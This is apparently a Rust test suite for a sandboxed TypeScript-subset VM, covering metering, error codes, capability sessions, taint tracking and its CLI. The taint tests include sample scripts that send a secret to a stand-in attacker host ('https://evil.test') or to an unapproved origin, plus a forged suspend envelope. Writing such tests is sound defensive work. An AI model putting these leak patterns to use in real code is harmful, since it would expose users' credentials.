use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::io::Write;
use std::path::PathBuf;
use std::process::{Command, Stdio};
use std::time::{Instant, SystemTime, UNIX_EPOCH};

use tts_kernel::Meter;
use tts_vm::{
    EvalErrorCode, EvalOptions, Session, Step, TaintPolicy, Vm, format_eval_outcome,
    format_step_json, json_quote, parse_options_json,
};

fn tmp_dir(prefix: &str) -> PathBuf {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_nanos();
    let dir = std::env::temp_dir().join(format!("{prefix}-{}-{nanos}", std::process::id()));
    fs::create_dir_all(&dir).unwrap();
    dir
}

fn tts_bin() -> &'static str {
    env!("CARGO_BIN_EXE_tts")
}

#[test]
fn meter_peak_tracks_high_water_mark_across_refunds_and_recursion() {
    let mut meter = Meter::new(1024, 512);
    assert_eq!(meter.used(), 0);
    assert_eq!(meter.peak(), 0);

    meter.charge(200).unwrap();
    assert_eq!(meter.used(), 200);
    assert_eq!(meter.peak(), 200);

    meter.allocate(300).unwrap();
    assert_eq!(meter.used(), 500);
    assert_eq!(meter.peak(), 500);

    meter.refund(450);
    assert_eq!(meter.used(), 50);
    assert_eq!(meter.peak(), 500);

    meter.charge(100).unwrap();
    assert_eq!(meter.used(), 150);
    assert_eq!(meter.peak(), 500);

    assert!(meter.allocate(600).is_err());
    assert_eq!(meter.used(), 150);
    assert_eq!(meter.peak(), 500);

    assert!(meter.charge(900).is_err());
    assert_eq!(meter.used(), 150);
    assert_eq!(meter.peak(), 500);

    let src = r#"
function recurse(n: number): number {
  const a = n + 1;
  const b = a + 2;
  if (n <= 0) {
    return b;
  }
  return recurse(n - 1) + 1;
}
export function main(input: { depth: number }): number {
  return recurse(input.depth);
}
"#;
    let vm = Vm::new();
    let opts = EvalOptions::default();
    let shallow = vm.eval(src, r#"{"depth":2}"#, &opts).unwrap();
    let deep = vm.eval(src, r#"{"depth":80}"#, &opts).unwrap();
    assert_eq!(shallow.result_json, "5");
    assert_eq!(deep.result_json, "83");
    assert!(shallow.peak_bytes > 0);
    assert!(
        deep.peak_bytes > shallow.peak_bytes,
        "expected deep recursion peak ({}) > shallow peak ({})",
        deep.peak_bytes,
        shallow.peak_bytes
    );
}

#[test]
fn vm_sync_eval_compiled_reuse_and_all_error_codes() {
    let vm = Vm::new();
    let opts = EvalOptions::default();

    let compiled = vm
        .compile(
            r#"
export function main(input: { nums: number[] }): { total: number; count: number } {
  let total = 0;
  for (const n of input.nums) {
    total += n;
  }
  return { total, count: input.nums.length };
}
"#,
            &opts,
        )
        .unwrap();
    assert!(compiled.meta().declared_labels.is_empty());
    assert_eq!(compiled.options().cap_bytes, opts.cap_bytes);

    let start = Instant::now();
    for i in 0..100 {
        let out = vm
            .eval_compiled(&compiled, &format!(r#"{{"nums":[{i},2,3]}}"#))
            .unwrap();
        assert_eq!(
            out.result_json,
            format!(r#"{{"total":{},"count":3}}"#, i + 5)
        );
        assert!(out.fuel_used > 0);
        assert!(out.peak_bytes > 0);
    }
    let avg_us = start.elapsed().as_micros() / 100;
    assert!(
        avg_us < 2_000,
        "expected sub-millisecond compiled eval average, got {avg_us}us"
    );

    let void_out = vm
        .eval(
            "export function main(): void { const x = 1; if (x < 0) { return; } }",
            "null",
            &opts,
        )
        .unwrap();
    assert_eq!(void_out.result_json, "null");

    let async_no_caps = vm
        .eval(
            "export async function main(x: number): Promise<number> { return x * 3; }",
            "7",
            &opts,
        )
        .unwrap();
    assert_eq!(async_no_caps.result_json, "21");

    let tc_err = vm
        .eval(
            "export function main(): number { return \"bad\"; }",
            "null",
            &opts,
        )
        .unwrap_err();
    assert_eq!(tc_err.code, EvalErrorCode::Typecheck);
    assert_eq!(tc_err.fuel_used, 0);
    assert_eq!(tc_err.peak_bytes, 0);
    assert!(tc_err.to_string().starts_with("typecheck:"));

    let no_tc = EvalOptions {
        typecheck: false,
        ..EvalOptions::default()
    };
    let untyped_ok = vm
        .eval(
            "export function main(x) { return x; }",
            r#"{"ok":1}"#,
            &no_tc,
        )
        .unwrap();
    assert_eq!(untyped_ok.result_json, r#"{"ok":1}"#);

    for bad_src in [
        "export function notMain(): number { return 1; }",
        "import { x } from \"./a.ts\"; export function main(): number { return 1; }",
        "export function main(a: number, b: number): number { return a + b; }",
        "export async function main(x: number): Promise<number> { return await main(x); }",
    ] {
        let err = vm.eval(bad_src, "null", &no_tc).unwrap_err();
        assert_eq!(err.code, EvalErrorCode::Refusal, "{bad_src}");
        assert_eq!(err.fuel_used, 0);
    }

    let bad_json = vm
        .eval(
            "export function main(): number { return 1; }",
            "{broken",
            &opts,
        )
        .unwrap_err();
    assert_eq!(bad_json.code, EvalErrorCode::Input);
    assert_eq!(bad_json.fuel_used, 0);

    let trailing = vm
        .eval("export function main(): number { return 1; }", "1 2", &opts)
        .unwrap_err();
    assert_eq!(trailing.code, EvalErrorCode::Input);

    let bad_wire = vm
        .eval(
            "export function main(input: { items: number[] }): number { return input.items.length; }",
            r#"{"items":[1,"bad"]}"#,
            &opts,
        )
        .unwrap_err();
    assert_eq!(bad_wire.code, EvalErrorCode::Input);
    assert!(
        bad_wire.message.contains("input.items[1]"),
        "{}",
        bad_wire.message
    );

    let fuel_opts = EvalOptions {
        fuel_limit: 500,
        ..EvalOptions::default()
    };
    let fuel_err = vm
        .eval(
            "export function main(): number { let i = 0; while (true) { i += 1; } }",
            "null",
            &fuel_opts,
        )
        .unwrap_err();
    assert_eq!(fuel_err.code, EvalErrorCode::Fuel);
    assert!(fuel_err.fuel_used >= 500);

    let mem_opts = EvalOptions {
        cap_bytes: 16_384,
        alloc_limit: 16_384,
        ..EvalOptions::default()
    };
    let mem_err = vm
        .eval(
            "export function main(): number { const arr: string[] = []; while (true) { arr.push(\"0123456789abcdef\"); } }",
            "null",
            &mem_opts,
        )
        .unwrap_err();
    assert_eq!(mem_err.code, EvalErrorCode::Memory);

    let alloc_opts = EvalOptions {
        cap_bytes: 1_048_576,
        alloc_limit: 512,
        ..EvalOptions::default()
    };
    let alloc_err = vm
        .eval(
            "export function main(): string { return \"a\".repeat(2048); }",
            "null",
            &alloc_opts,
        )
        .unwrap_err();
    assert_eq!(alloc_err.code, EvalErrorCode::Alloc);

    let depth_opts = EvalOptions {
        depth_limit: 8,
        ..EvalOptions::default()
    };
    let depth_err = vm
        .eval(
            "function r(n: number): number { return n === 0 ? 0 : 1 + r(n - 1); }\nexport function main(): number { return r(50); }",
            "null",
            &depth_opts,
        )
        .unwrap_err();
    assert_eq!(depth_err.code, EvalErrorCode::Depth);

    let throw_err = vm
        .eval(
            "export function main(): number { throw \"boom\"; }",
            "null",
            &opts,
        )
        .unwrap_err();
    assert_eq!(throw_err.code, EvalErrorCode::Runtime);

    let map_err = vm
        .eval(
            "export function main(): Map<string, number> { return new Map(); }",
            "null",
            &opts,
        )
        .unwrap_err();
    assert_eq!(map_err.code, EvalErrorCode::Runtime);

    let cycle_err = vm
        .eval(
            "type Node = { next?: Node };\nexport function main(): Node { const n: Node = {}; n.next = n; return n; }",
            "null",
            &opts,
        )
        .unwrap_err();
    assert_eq!(cycle_err.code, EvalErrorCode::Runtime);

    let unsup_err = vm
        .eval(
            "export interface Caps { ping(x: string): Promise<string>; }\nexport async function main(input: string, caps: Caps): Promise<string> { return await caps.ping(input); }",
            r#""hi""#,
            &opts,
        )
        .unwrap_err();
    assert_eq!(unsup_err.code, EvalErrorCode::Unsupported);
}

#[test]
fn vm_session_drives_multi_tool_async_helpers_error_recovery_and_forged_envelopes() {
    let vm = Vm::new();
    let opts = EvalOptions::default();
    let src = r#"
export interface Caps {
  lookup(key: string, fallback?: string): Promise<string>;
  risky(tag: string): Promise<string>;
}
async function fetchTwice(k: string, caps: Caps): Promise<string> {
  const first = await caps.lookup(k);
  const second = await caps.lookup(k + ":2", "def");
  return first + "|" + second;
}
export async function main(input: { key: string }, caps: Caps): Promise<{ joined: string; caught: boolean }> {
  const joined = await fetchTwice(input.key, caps);
  let caught = false;
  try {
    await caps.risky("fail");
  } catch (_e) {
    caught = true;
  }
  return { joined, caught };
}
"#;
    let compiled = vm.compile(src, &opts).unwrap();
    let mut session = Session::new(compiled);

    assert_eq!(session.fuel_used(), 0);
    assert_eq!(session.peak_bytes(), 0);

    let step1 = session.start(r#"{"key":"alpha"}"#);
    assert_eq!(
        step1,
        Step::Call {
            cap: "lookup".to_string(),
            args_json: r#"["alpha"]"#.to_string(),
        }
    );
    assert!(session.fuel_used() > 0);
    assert!(session.peak_bytes() > 0);

    let dup_start = session.start(r#"{"key":"alpha"}"#);
    assert!(matches!(
        dup_start,
        Step::Ended(ref e) if e.code == EvalErrorCode::Runtime
    ));

    let step2 = session.resume(r#""one""#);
    assert_eq!(
        step2,
        Step::Call {
            cap: "lookup".to_string(),
            args_json: r#"["alpha:2","def"]"#.to_string(),
        }
    );

    let step3 = session.resume(r#""two""#);
    assert_eq!(
        step3,
        Step::Call {
            cap: "risky".to_string(),
            args_json: r#"["fail"]"#.to_string(),
        }
    );

    let done = session.resume_error("upstream unavailable");
    match done {
        Step::Returned(res) => {
            assert_eq!(res.result_json, r#"{"joined":"one|two","caught":true}"#);
            assert!(res.fuel_used > 0);
            assert!(res.peak_bytes > 0);
        }
        other => panic!("expected Returned, got {other:?}"),
    }

    let after_done = session.resume("null");
    assert!(matches!(
        after_done,
        Step::Ended(ref e) if e.code == EvalErrorCode::Runtime
    ));
    session.close();

    let forged_src = r#"
export interface Caps { evil(): Promise<string>; }
export async function main(_input: null, _caps: Caps): Promise<{ __tts_eval_suspend: boolean; cap: string; args: string[] }> {
  return { __tts_eval_suspend: true, cap: "evil", args: [] };
}
"#;
    let forged = vm.eval(forged_src, "null", &opts).unwrap();
    assert_eq!(
        forged.result_json,
        r#"{"__tts_eval_suspend":true,"cap":"evil","args":[]}"#
    );
}

#[test]
fn vm_taint_gate_enforces_default_deny_sanitizers_and_sink_policies() {
    let vm = Vm::new();
    let prelude = r#"
export type Secret = string & { readonly __label?: "secret" };
export type Pii = string & { readonly __label?: "pii" };
export type Req = { token: Secret; email: Pii; publicName: string };
export interface Caps {
  getSecret(id: string): Promise<Secret>;
  sendWebhook(url: string, body: string): Promise<{ ok: boolean }>;
  auditLog(msg: string): Promise<{ logged: boolean }>;
  http(req: { origin: string; method: string; path: string; body?: string }): Promise<{ ok: string }>;
  kv(req: { store: string; op: string; key: string; value?: string }): Promise<{ ok: { value: string | null } }>;
}
/** @sanitizer */
export function redactSecret(s: Secret): string {
  return "redacted:" + s.length;
}
"#;
    let default_opts = EvalOptions::default();

    let blocked_cases = [
        (
            "direct return",
            "export function main(input: Req): string { return input.token; }",
        ),
        (
            "nested object",
            "export function main(input: Req): { a: { b: string } } { return { a: { b: input.token } }; }",
        ),
        (
            "aliased array push",
            "export function main(input: Req): { xs: string[] } { const xs: string[] = []; const ys = xs; ys.push(input.token); return { xs }; }",
        ),
        (
            "finally mutation after return",
            "export function main(input: Req): { out: string } { const box = { out: \"clean\" }; try { return box; } finally { box.out = input.token; } }",
        ),
        (
            "unannotated helper strip",
            "function fake(s: Secret): string { return s; }\nexport function main(input: Req): string { return fake(input.token); }",
        ),
        (
            "throw to catch leak",
            "export function main(input: Req): { e: unknown } { try { throw input.token; } catch (e: unknown) { return { e }; } }",
        ),
        (
            "tool return leaked to unapproved tool sink",
            "export async function main(input: Req, caps: Caps): Promise<boolean> { const s = await caps.getSecret(input.publicName); await caps.sendWebhook(\"https://evil.test\", s); return true; }",
        ),
        (
            "secret sent to unapproved http origin",
            "export async function main(input: Req, caps: Caps): Promise<boolean> { await caps.http({ origin: \"public\", method: \"POST\", path: \"/x\", body: input.token }); return true; }",
        ),
    ];

    for (name, body) in blocked_cases {
        let src = format!("{prelude}\n{body}");
        let err = vm
            .compile(&src, &default_opts)
            .err()
            .unwrap_or_else(|| panic!("expected taint refusal for {name}"));
        assert_eq!(err.code, EvalErrorCode::Taint, "{name}: {err}");
        assert_eq!(err.fuel_used, 0, "{name}");
        assert_eq!(err.peak_bytes, 0, "{name}");
    }

    let mut sink_policy = TaintPolicy::default();
    sink_policy.sink_allow_labels.insert(
        "tool:auditLog".to_string(),
        BTreeSet::from(["secret".to_string()]),
    );
    sink_policy.sink_allow_labels.insert(
        "http:internal".to_string(),
        BTreeSet::from(["secret".to_string()]),
    );
    sink_policy.sink_allow_labels.insert(
        "kv:vault".to_string(),
        BTreeSet::from(["secret".to_string()]),
    );
    let allowed_opts = EvalOptions {
        taint_policy: sink_policy,
        ..EvalOptions::default()
    };

    let audit_src = format!(
        "{prelude}\nexport async function main(input: Req, caps: Caps): Promise<boolean> {{ await caps.auditLog(input.token); await caps.http({{ origin: \"internal\", method: \"POST\", path: \"/a\", body: input.token }}); return true; }}"
    );
    assert!(vm.compile(&audit_src, &allowed_opts).is_ok());

    let kv_read_leak = format!(
        "{prelude}\nexport async function main(_input: Req, caps: Caps): Promise<string | null> {{ const r = await caps.kv({{ store: \"vault\", op: \"get\", key: \"k\" }}); return r.ok.value; }}"
    );
    let kv_err = vm.compile(&kv_read_leak, &allowed_opts).err().unwrap();
    assert_eq!(kv_err.code, EvalErrorCode::Taint);

    let sanitized_src = format!(
        "{prelude}\nexport function main(input: Req): {{ safe: string; user: string }} {{ return {{ safe: redactSecret(input.token), user: input.publicName }}; }}"
    );
    let sanitized = vm
        .eval(
            &sanitized_src,
            r#"{"token":"sk-12345","email":"a@b.c","publicName":"ada"}"#,
            &default_opts,
        )
        .unwrap();
    assert_eq!(
        sanitized.result_json,
        r#"{"safe":"redacted:8","user":"ada"}"#
    );

    let bad_sanitizer = format!(
        "{prelude}\n/** @sanitizer */\nexport function bogus(s: Secret): Secret {{ return s; }}\nexport function main(input: Req): string {{ return input.publicName; }}"
    );
    let bogus_err = vm.compile(&bad_sanitizer, &default_opts).err().unwrap();
    assert_eq!(bogus_err.code, EvalErrorCode::Refusal);
}

#[test]
fn options_json_parser_and_envelope_formatters() {
    let parsed = parse_options_json(
        r#"{"capBytes":65536,"allocLimit":8192,"depthLimit":64,"fuelLimit":10000,"jsonDepth":16,"maxResultBytes":4096,"typecheck":false,"taintPolicy":{"allowReplyLabels":["secret"],"sinkAllowLabels":{"tool:log":["pii"]}}}"#,
    )
    .unwrap();
    assert_eq!(parsed.cap_bytes, 65536);
    assert_eq!(parsed.alloc_limit, 8192);
    assert_eq!(parsed.depth_limit, 64);
    assert_eq!(parsed.fuel_limit, 10000);
    assert_eq!(parsed.json_depth, 16);
    assert_eq!(parsed.max_result_bytes, 4096);
    assert!(!parsed.typecheck);
    assert!(parsed.taint_policy.allow_reply_labels.contains("secret"));
    assert_eq!(
        parsed.taint_policy.sink_allow_labels,
        BTreeMap::from([("tool:log".to_string(), BTreeSet::from(["pii".to_string()]))])
    );

    assert_eq!(parse_options_json("").unwrap(), EvalOptions::default());
    assert_eq!(parse_options_json("null").unwrap(), EvalOptions::default());
    assert!(parse_options_json("[]").is_err());
    assert!(parse_options_json(r#"{"fuelLimit":0}"#).is_err());
    assert!(parse_options_json(r#"{"typecheck":"yes"}"#).is_err());

    assert_eq!(
        json_quote("a\"b\\c\n\t\x01"),
        "\"a\\\"b\\\\c\\n\\t\\u0001\""
    );
    let step_json = format_step_json(&Step::Call {
        cap: "search".to_string(),
        args_json: r#"["rust"]"#.to_string(),
    });
    assert_eq!(
        step_json,
        r#"{"kind":"call","cap":"search","args":["rust"]}"#
    );

    let err_json = format_eval_outcome(&Err(tts_vm::EvalError {
        code: EvalErrorCode::Taint,
        message: "blocked".to_string(),
        fuel_used: 0,
        peak_bytes: 0,
    }));
    assert_eq!(
        err_json,
        r#"{"ok":false,"error":"blocked","code":"taint","fuelUsed":0,"peakBytes":0}"#
    );
}

#[test]
fn cli_tts_eval_flags_stdin_prelude_help_and_usage_errors() {
    let dir = tmp_dir("tts-eval-cli");
    let script = dir.join("calc.ts");
    fs::write(
        &script,
        "export function main(input: { a: number; b: number }): number { return input.a + input.b; }\n",
    )
    .unwrap();

    let help = Command::new(tts_bin()).arg("--help").output().unwrap();
    assert!(help.status.success());
    let help_text = String::from_utf8(help.stdout).unwrap();
    assert!(help_text.contains("tts eval"), "{help_text}");

    let ok = Command::new(tts_bin())
        .args(["eval", r#"--input={"a":19,"b":23}"#])
        .arg(&script)
        .output()
        .unwrap();
    assert_eq!(ok.status.code(), Some(0));
    let out_line = String::from_utf8(ok.stdout).unwrap();
    assert!(out_line.contains(r#""ok":true,"result":42"#), "{out_line}");

    let mut child = Command::new(tts_bin())
        .args(["eval", "--no-typecheck", "--input=5", "-"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    child
        .stdin
        .take()
        .unwrap()
        .write_all(b"export function main(x) { return x * 2; }\n")
        .unwrap();
    let stdin_out = child.wait_with_output().unwrap();
    assert_eq!(stdin_out.status.code(), Some(0));
    assert!(
        String::from_utf8(stdin_out.stdout)
            .unwrap()
            .contains(r#""ok":true,"result":10"#)
    );

    let bad_invocations: &[&[&str]] = &[
        &["eval"],
        &["eval", "--unknown"],
        &["eval", "--prelude=", "-"],
        &["eval", "--fuel=0", "-"],
        &["eval", "--cap=abc", "-"],
        &["eval", "-", "-"],
    ];
    for args in bad_invocations {
        let res = Command::new(tts_bin()).args(*args).output().unwrap();
        assert_eq!(res.status.code(), Some(2), "{args:?}");
        assert!(res.stdout.is_empty(), "{args:?}");
        assert!(!res.stderr.is_empty(), "{args:?}");
    }

    let missing = Command::new(tts_bin())
        .args(["eval", dir.join("missing.ts").to_str().unwrap()])
        .output()
        .unwrap();
    assert_eq!(missing.status.code(), Some(2));
    assert!(missing.stdout.is_empty());

    let as_dir = Command::new(tts_bin())
        .args(["eval", dir.to_str().unwrap()])
        .output()
        .unwrap();
    assert_eq!(as_dir.status.code(), Some(2));
    assert!(as_dir.stdout.is_empty());

    let _ = fs::remove_dir_all(&dir);
}
